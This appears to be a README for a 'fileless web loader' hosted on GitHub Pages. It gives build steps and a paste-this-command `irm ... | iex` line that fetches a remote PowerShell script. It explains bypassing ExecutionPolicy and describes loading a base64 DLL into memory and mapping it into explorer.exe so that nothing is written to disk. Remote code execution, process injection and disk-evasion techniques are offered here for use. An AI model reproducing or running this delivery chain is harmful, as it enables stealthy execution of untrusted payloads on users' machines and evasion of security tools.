# fileless web loader

GitHub Pages (source: `/docs`) serves:

- `run.ps1` — one-line loader
- `payload.b64` — base64 of `AstaInternalFileless.dll`, never a file on the runner's disk
- `index.html` — landing page

## Build

On a machine with the MinGW-w64 toolchain on PATH:

```powershell
powershell -NoProfile -ExecutionPolicy Bypass -File .\build_fileless_web.ps1 `
  -BaseUrl 'https://<user>.github.io/<repo>/fileless' `
  -Worker  'https://asta-licensing.nestaware.workers.dev'
```

This compiles the payload, base64s it into `docs/fileless/payload.b64`, and stamps
the real URLs into `run.ps1` and `index.html`.

## Run

Paste directly into 64-bit Windows PowerShell (do **not** save and run `.\run.ps1` directly, as Windows `ExecutionPolicy` blocks unsigned local `.ps1` files):

```powershell
$env:ASTA_KEY = 'ASTA-...'
irm https://lioeakoala-beep.github.io/web/fileless/run.ps1 | iex
```

If running from a saved local `run.ps1`, bypass ExecutionPolicy explicitly:

```powershell
powershell -NoProfile -ExecutionPolicy Bypass -File .\run.ps1
```

The script checks the key against `/validate` (ECDSA-P256 signature verified with
the embedded public key), fetches the payload as base64 into memory, hands the
signed grant in RAM into `explorer.exe` alongside the mapped payload, and exits
PowerShell. No EXE or DLL is written to disk.

## Notes

- Change `$PubHex` in `run.ps1` to your own `PUB_XY_HEX` from `worker/gen-keys.mjs`.
- Change `$Worker` to your deployed Worker origin.
- `payload.b64` is generated, not committed by hand.
